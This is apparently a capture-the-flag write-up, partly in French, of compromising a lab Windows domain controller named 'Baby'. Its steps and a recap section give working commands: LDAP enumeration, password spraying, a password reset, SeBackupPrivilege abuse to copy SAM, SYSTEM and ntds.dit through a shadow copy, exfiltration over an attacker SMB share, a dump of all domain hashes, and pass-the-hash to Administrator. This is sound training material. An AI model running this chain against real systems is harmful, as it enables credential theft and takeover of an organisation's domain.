# Baby

# nmap

```shell
target_IP=10.129.234.71;ports=$(nmap -p- --min-rate=1000 -T4 "$target_IP" | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//); echo $ports
53,88,135,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49669,53741,53753,54720,61730,61731

nmap -p$ports -sV -sC $target_IP
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 10:51 +0100
Nmap scan report for 10.129.234.71
Host is up (0.024s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-22 09:51:23Z)
135/tcp   open  msrpc         Microsoft Windows RPC
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=BabyDC.baby.vl
| Not valid before: 2026-12-21T09:18:25
|_Not valid after:  2027-06-22T09:18:25
| rdp-ntlm-info: 
|   Target_Name: BABY
|   NetBIOS_Domain_Name: BABY
|   NetBIOS_Computer_Name: BABYDC
|   DNS_Domain_Name: baby.vl
|   DNS_Computer_Name: BabyDC.baby.vl
|   DNS_Tree_Name: baby.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-22T09:52:11+00:00
|_ssl-date: 2026-12-22T09:52:31+00:00; 0s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
53741/tcp open  msrpc         Microsoft Windows RPC
53753/tcp open  msrpc         Microsoft Windows RPC
54720/tcp open  msrpc         Microsoft Windows RPC
61730/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
61731/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: BABYDC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-22T09:52:12
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 76.01 seconds
```

# ldap

```shell
ldapsearch -x -H ldap://10.129.234.71 -s base -b "" namingContexts defaultNamingContext
ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl"
ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" '(&(objectClass=user)(!(objectClass=computer)))' sAMAccountName displayName description
```

```
# Teresa Bell, it, baby.vl
dn: CN=Teresa Bell,OU=it,DC=baby,DC=vl
description: Set initial password to BabyStart123!
displayName: Teresa Bell
sAMAccountName: Teresa.Bell
```
```
Teresa.Bell
BabyStart123!
```
### Listing user

```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" '(&(objectClass=user)(!(objectClass=computer)))' sAMAccountName | grep sAMAccountName: | cut -d ':' -f 2 > user.txt

┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ cat user.txt  
 Guest
 Jacqueline.Barnett
 Ashley.Webb
 Hugh.George
 Leonard.Dyer
 Connor.Wilkinson
 Joseph.Hughes
 Kerry.Wilson
 Teresa.Bell
```

#### hydra
```shell
hydra -L user.txt -p 'BabyStart123!' ldap3://10.129.234.71 -t 1 -V 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-22 14:42:41
[DATA] max 1 task per 1 server, overall 1 task, 9 login tries (l:9/p:1), ~9 tries per task
[DATA] attacking ldap3://10.129.234.71:389/
[ATTEMPT] target 10.129.234.71 - login "Guest" - pass "BabyStart123!" - 1 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Jacqueline.Barnett" - pass "BabyStart123!" - 2 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Ashley.Webb" - pass "BabyStart123!" - 3 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Hugh.George" - pass "BabyStart123!" - 4 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Leonard.Dyer" - pass "BabyStart123!" - 5 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Connor.Wilkinson" - pass "BabyStart123!" - 6 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Joseph.Hughes" - pass "BabyStart123!" - 7 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Kerry.Wilson" - pass "BabyStart123!" - 8 of 9 [child 0] (0/0)
[ATTEMPT] target 10.129.234.71 - login "Teresa.Bell" - pass "BabyStart123!" - 9 of 9 [child 0] (0/0)
1 of 1 target completed, 0 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-22 14:42:42

```

#### nxc
```shell
nxc ldap baby.vl -u user.txt -p 'BabyStart123!' --continue-on-success
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Guest:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123!
```

#### extra user

```shell
ldapsearch -x -b "dc=baby, dc=vl" "*" -H ldap://BabyDC.baby.vl "(&(objectCategory=person)(objectClass=user)(description=*))" sAMAccountName description | grep dn | cut -d ':' -f2 | sed 's/^ //g' | cut -d ',' -f1 | sed 's/CN=//g' | grep -v -f user.txt > user2.txt

Administrator
krbtgt
Domain Computers
Domain Controllers
Schema Admins
Enterprise Admins
Cert Publishers
Domain Admins
Domain Users
Group Policy Creator Owners
RAS and IAS Servers
Allowed RODC Password Replication Group
Denied RODC Password Replication Group
Read-only Domain Controllers
Enterprise Read-only Domain Controllers
Cloneable Domain Controllers
Protected Users
Key Admins
Enterprise Key Admins
DnsAdmins
DnsUpdateProxy
dev
Ian Walker
it
Caroline Robinson
```
On épure
```shell
cat user2.txt      
Administrator
Ian.Walker
Caroline.Robinson
```

#### nxc
bingo
```shell
nxc ldap baby.vl -u user2.txt -p 'BabyStart123!' --continue-on-success
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Administrator:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Ian.Walker:BabyStart123! 
LDAP        10.129.234.71   389    BABYDC           [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE
```

# foothold

#### smbpasswd

On change le passwod de caroline

```shell
smbpasswd -U caroline.robinson -r baby.vl
Old SMB password:
New SMB password:
Retype new SMB password:
Password changed for user caroline.robinson
```

On se connecte avec son nouveau password

```shell
evil-winrm -i baby.vl -u caroline.robinson   
Enter Password: 
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
/usr/lib/ruby/gems/3.3.0/gems/rexml-3.4.4/lib/rexml/xpath.rb:67: warning: REXML::XPath.each, REXML::XPath.first, REXML::XPath.match dropped support for nodeset...
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents> 
```

## user flag

```powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> dir


    Directory: C:\Users\Caroline.Robinson\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/29/2026   4:31 PM             34 user.txt
```

# PrivEsc

```powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

## SeBackupPrivilege
### dump registre
```powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> reg save hklm\sam C:\Temp\sam
The operation completed successfully.

*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> reg save hklm\system C:\Temp\system
The operation completed successfully.

*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> reg save hklm\security C:\Temp\security
reg.exe : ERROR: Access is denied.
    + CategoryInfo          : NotSpecified: (ERROR: Access is denied.:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
```

### dump sam

aucun probleme pour sam
```shell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Desktop> download C:/Temp/sam
                                        
Info: Downloading C:/Temp/sam to sam
Info: Download successful!
```

Par contre system impossible après plusieurs éssai, le DL est constamment coupé
```shell
*Evil-WinRM* PS C:\Temp> download system
                                        
Info: Downloading C:\Temp\system to system
Error: Download failed. Check filenames or paths: uninitialized constant WinRM::FS::FileManager::EstandardError
```

Changement de méthode  
Création d'un partage smb
```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ impacket-smbserver share $(pwd) -smb2support -username lab -password lab
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 
```

```shell
*Evil-WinRM* PS C:\Temp> dir


    Directory: C:\Temp


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/29/2026   4:46 PM          49152 sam
-a----        12/29/2026   4:46 PM       20480000 system


*Evil-WinRM* PS C:\Temp> net use Z: \\10.10.15.45\share /user:lab lab
The command completed successfully.
*Evil-WinRM* PS C:\Temp> copy c:\Temp\system Z:\
*Evil-WinRM* PS C:\Temp> 
```
```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ ls -al   
total 20060
drwxrwxr-x 2 kali kali     4096 Dec 29 18:06 .
drwxrwxr-x 9 kali kali     4096 Dec 22 12:09 ..
-rw-rw-r-- 1 kali kali    49152 Dec 29 17:57 sam
-rw-rw-r-- 1 kali kali 20480000 Dec 29 17:46 system
```

### bad hash

```shell
impacket-secretsdump -sam sam -system system LOCAL                     
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x191d5d3fd5b0b51888453de8541d7e88
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8d992faed38128ae85e95fa35868bb43:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Cleaning up... 
```

```shell
evil-winrm -i baby.vl -u 'administrator' -H '8d992faed38128ae85e95fa35868bb43'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Error: Cannot establish connection to remote endpoint. Check credentials and network.
                                        
Error: WinRM::WinRMAuthorizationError: WinRM::WinRMAuthorizationError
```

### récupération du NTDS.dit

Le fichier étant utilisé, on ne peut pas le récupérer tel quel, il va donc falloir le snapshotter et récupérer le fichier du snapshot

```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ cat backup_script.txt 
set context persistent
set metadata C:\Temp\s.cab
begin backup
add volume C: alias drv0
create
expose %drv0% F:
end backup
exit
```
```powershell
*Evil-WinRM* PS C:\Temp> upload backup_script.txt .\
Info: Upload successful!
*Evil-WinRM* PS C:\Temp> dir


    Directory: C:\Temp


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/29/2026   5:42 PM            138 backup_script.txt
-a----        12/29/2026   4:46 PM          49152 sam
-a----        12/29/2026   4:46 PM       20480000 system
```
le fichier ne fonctionnant pas tel quel, je le transforme avec unix2dos
```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ unix2dos backup_script.txt 
unix2dos: converting file backup_script.txt to DOS format...
```
et la c'est ok
```powershell
*Evil-WinRM* PS C:\Temp> diskshadow /s "C:\Temp/backup_script.txt"
Microsoft DiskShadow version 1.0
Copyright (C) 2013 Microsoft Corporation
On computer:  BABYDC,  12/29/2026 5:50:54 PM

-> set context persistent
-> set metadata C:\Temp\s.cab
-> begin backup
-> add volume C: alias drv0
-> create
Alias drv0 for shadow ID {24c2d23c-5032-4572-845b-2661958c3a6c} set as environment variable.
Alias VSS_SHADOW_SET for shadow set ID {e4731f86-6709-47f9-a99a-17e858a437f5} set as environment variable.

Querying all shadow copies with the shadow copy set ID {e4731f86-6709-47f9-a99a-17e858a437f5}

	* Shadow copy ID = {24c2d23c-5032-4572-845b-2661958c3a6c}		%drv0%
		- Shadow copy set: {e4731f86-6709-47f9-a99a-17e858a437f5}	%VSS_SHADOW_SET%
		- Original count of shadow copies = 1
		- Original volume name: \\?\Volume{711fc68a-0000-0000-0000-100000000000}\ [C:\]
		- Creation time: 12/29/2026 5:51:12 PM
		- Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
		- Originating machine: BabyDC.baby.vl
		- Service machine: BabyDC.baby.vl
		- Not exposed
		- Provider ID: {b5946137-7b9f-4925-af80-51abd60b20d5}
		- Attributes:  No_Auto_Release Persistent Differential

Number of shadow copies listed: 1
-> expose %drv0% F:
-> %drv0% = {24c2d23c-5032-4572-845b-2661958c3a6c}
The shadow copy was successfully exposed as F:\.
-> end backup
-> exit
```

```powershell
*Evil-WinRM* PS C:\Temp> robocopy /B F:\Windows\NTDS C:\Temp ntds.dit
*Evil-WinRM* PS C:\Temp> copy ntds.dit Z:\
```

```shell
┌──(kali㉿kali)-[~/htb/machine/baby]
└─$ impacket-secretsdump -ntds ntds.dit -system system LOCAL
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x191d5d3fd5b0b51888453de8541d7e88
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 41d56bf9b458d01951f592ee4ba00ea6
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BABYDC$:1000:aad3b435b51404eeaad3b435b51404ee:3d538eabff6633b62dbaa5fb5ade3b4d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6da4842e8c24b99ad21a92d620893884:::
baby.vl\Jacqueline.Barnett:1104:aad3b435b51404eeaad3b435b51404ee:20b8853f7aa61297bfbc5ed2ab34aed8:::
baby.vl\Ashley.Webb:1105:aad3b435b51404eeaad3b435b51404ee:02e8841e1a2c6c0fa1f0becac4161f89:::
baby.vl\Hugh.George:1106:aad3b435b51404eeaad3b435b51404ee:f0082574cc663783afdbc8f35b6da3a1:::
baby.vl\Leonard.Dyer:1107:aad3b435b51404eeaad3b435b51404ee:b3b2f9c6640566d13bf25ac448f560d2:::
baby.vl\Ian.Walker:1108:aad3b435b51404eeaad3b435b51404ee:0e440fd30bebc2c524eaaed6b17bcd5c:::
baby.vl\Connor.Wilkinson:1110:aad3b435b51404eeaad3b435b51404ee:e125345993f6258861fb184f1a8522c9:::
baby.vl\Joseph.Hughes:1112:aad3b435b51404eeaad3b435b51404ee:31f12d52063773769e2ea5723e78f17f:::
baby.vl\Kerry.Wilson:1113:aad3b435b51404eeaad3b435b51404ee:181154d0dbea8cc061731803e601d1e4:::
baby.vl\Teresa.Bell:1114:aad3b435b51404eeaad3b435b51404ee:7735283d187b758f45c0565e22dc20d8:::
baby.vl\Caroline.Robinson:1115:aad3b435b51404eeaad3b435b51404ee:77599f3ee1fb5f933da0311f3884b9de:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hmac-sha1-96:ad08cbabedff5acb70049bef721524a23375708cadefcb788704ba00926944f4
Administrator:aes128-cts-hmac-sha1-96:ac7aa518b36d5ea26de83c8d6aa6714d
Administrator:des-cbc-md5:d38cb994ae806b97
BABYDC$:aes256-cts-hmac-sha1-96:1a7d22edfaf3a8083f96a0270da971b4a42822181db117cf98c68c8f76bcf192
BABYDC$:aes128-cts-hmac-sha1-96:406b057cd3a92a9cc719f23b0821a45b
BABYDC$:des-cbc-md5:8fef68979223d645
krbtgt:aes256-cts-hmac-sha1-96:9c578fe1635da9e96eb60ad29e4e4ad90fdd471ea4dff40c0c4fce290a313d97
krbtgt:aes128-cts-hmac-sha1-96:1541c9f79887b4305064ddae9ba09e14
krbtgt:des-cbc-md5:d57383f1b3130de5
baby.vl\Jacqueline.Barnett:aes256-cts-hmac-sha1-96:851185add791f50bcdc027e0a0385eadaa68ac1ca127180a7183432f8260e084
baby.vl\Jacqueline.Barnett:aes128-cts-hmac-sha1-96:3abb8a49cf283f5b443acb239fd6f032
baby.vl\Jacqueline.Barnett:des-cbc-md5:01df1349548a206b
baby.vl\Ashley.Webb:aes256-cts-hmac-sha1-96:fc119502b9384a8aa6aff3ad659aa63bab9ebb37b87564303035357d10fa1039
baby.vl\Ashley.Webb:aes128-cts-hmac-sha1-96:81f5f99fd72fadd005a218b96bf17528
baby.vl\Ashley.Webb:des-cbc-md5:9267976186c1320e
baby.vl\Hugh.George:aes256-cts-hmac-sha1-96:0ea359386edf3512d71d3a3a2797a75db3168d8002a6929fd242eb7503f54258
baby.vl\Hugh.George:aes128-cts-hmac-sha1-96:50b966bdf7c919bfe8e85324424833dc
baby.vl\Hugh.George:des-cbc-md5:296bec86fd323b3e
baby.vl\Leonard.Dyer:aes256-cts-hmac-sha1-96:6d8fd945f9514fe7a8bbb11da8129a6e031fb504aa82ba1e053b6f51b70fdddd
baby.vl\Leonard.Dyer:aes128-cts-hmac-sha1-96:35fd9954c003efb73ded2fde9fc00d5a
baby.vl\Leonard.Dyer:des-cbc-md5:022313dce9a252c7
baby.vl\Ian.Walker:aes256-cts-hmac-sha1-96:54affe14ed4e79d9c2ba61713ef437c458f1f517794663543097ff1c2ae8a784
baby.vl\Ian.Walker:aes128-cts-hmac-sha1-96:78dbf35d77f29de5b7505ee88aef23df
baby.vl\Ian.Walker:des-cbc-md5:bcb094c2012f914c
baby.vl\Connor.Wilkinson:aes256-cts-hmac-sha1-96:55b0af76098dfe3731550e04baf1f7cb5b6da00de24c3f0908f4b2a2ea44475e
baby.vl\Connor.Wilkinson:aes128-cts-hmac-sha1-96:9d4af8203b2f9e3ecf64c1cbbcf8616b
baby.vl\Connor.Wilkinson:des-cbc-md5:fda762e362ab7ad3
baby.vl\Joseph.Hughes:aes256-cts-hmac-sha1-96:2e5f25b14f3439bfc901d37f6c9e4dba4b5aca8b7d944957651655477d440d41
baby.vl\Joseph.Hughes:aes128-cts-hmac-sha1-96:39fa92e8012f1b3f7be63c7ca9fd6723
baby.vl\Joseph.Hughes:des-cbc-md5:02f1cd9e52e0f245
baby.vl\Kerry.Wilson:aes256-cts-hmac-sha1-96:db5f7da80e369ee269cd5b0dbaea74bf7f7c4dfb3673039e9e119bd5518ea0fb
baby.vl\Kerry.Wilson:aes128-cts-hmac-sha1-96:aebbe6f21c76460feeebea188affbe01
baby.vl\Kerry.Wilson:des-cbc-md5:1f191c8c49ce07fe
baby.vl\Teresa.Bell:aes256-cts-hmac-sha1-96:8bb9cf1637d547b31993d9b0391aa9f771633c8f2ed8dd7a71f2ee5b5c58fc84
baby.vl\Teresa.Bell:aes128-cts-hmac-sha1-96:99bf021e937e1291cc0b6e4d01d96c66
baby.vl\Teresa.Bell:des-cbc-md5:4cbcdc3de6b50ee9
baby.vl\Caroline.Robinson:aes256-cts-hmac-sha1-96:0c0a88daa3755c5dd1e78fefd0fc3747e964dcb5e8f478c59c9a050f9ddbcb45
baby.vl\Caroline.Robinson:aes128-cts-hmac-sha1-96:353f04112521919d231bac8a6ee79187
baby.vl\Caroline.Robinson:des-cbc-md5:c7f49e02674f1f45
[*] Cleaning up... 

```

```shell
┌──(kali㉿kali)-[~]
└─$ evil-winrm -i baby.vl -u 'administrator' -H 'ee4457ae59f1e3fbd764e33d9cef123d'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd "C:/Users/Administrator/Desktop/"
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/29/2026   4:31 PM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type "C:/Users/Administrator/Desktop/root.txt"
48ac43[SNIP]0d5ca90b43d
```

# Recap des commandes

```shell
target_IP=10.129.234.71;ports=$(nmap -p- --min-rate=1000 -T4 "$target_IP" | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//); echo $ports
nmap -p$ports -sV -sC $target_IP
```
```shell
ldapsearch -x -H ldap://10.129.234.71 -s base -b "" namingContexts defaultNamingContext
ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" '(&(objectClass=user)(!(objectClass=computer)))' sAMAccountName | grep sAMAccountName: | cut -d ':' -f 2 > user.txt
cat user.txt
```
```shell
hydra -L user.txt -p 'BabyStart123!' ldap3://10.129.234.71 -t 1 -V
nxc ldap baby.vl -u user.txt -p 'BabyStart123!' --continue-on-success
```
```shell
ldapsearch -x -b "dc=baby, dc=vl" "*" -H ldap://BabyDC.baby.vl "(&(objectCategory=person)(objectClass=user)(description=*))" sAMAccountName description | grep dn | cut -d ':' -f2 | sed 's/^ //g' | cut -d ',' -f1 | sed 's/CN=//g' | grep -v -f user.txt > user2.txt
nxc ldap baby.vl -u user2.txt -p 'BabyStart123!' --continue-on-success
```
```shell
smbpasswd -U caroline.robinson -r baby.vl
evil-winrm -i baby.vl -u caroline.robinson
```
```powershell
whoami /priv
reg save hklm\sam C:\Temp\sam
reg save hklm\system C:\Temp\system
```
```shell
download C:/Temp/sam
download C:/Temp/system
```
```shell
impacket-smbserver share $(pwd) -smb2support -username lab -password lab
```
```powershell
net use Z: \\10.10.15.45\share /user:lab lab
copy c:\Temp\system Z:\ 
```
```shell
impacket-secretsdump -sam sam -system system LOCAL
evil-winrm -i baby.vl -u 'administrator' -H '8d992faed38128ae85e95fa35868bb43'
upload backup_script.txt .\
unix2dos backup_script.txt
```
```powershell
diskshadow /s "C:\Temp/backup_script.txt"
robocopy /B F:\Windows\NTDS C:\Temp ntds.dit
copy ntds.dit Z:
```
```shell
impacket-secretsdump -ntds ntds.dit -system system LOCAL
evil-winrm -i baby.vl -u 'administrator' -H 'ee4457ae59f1e3fbd764e33d9cef123d'
```
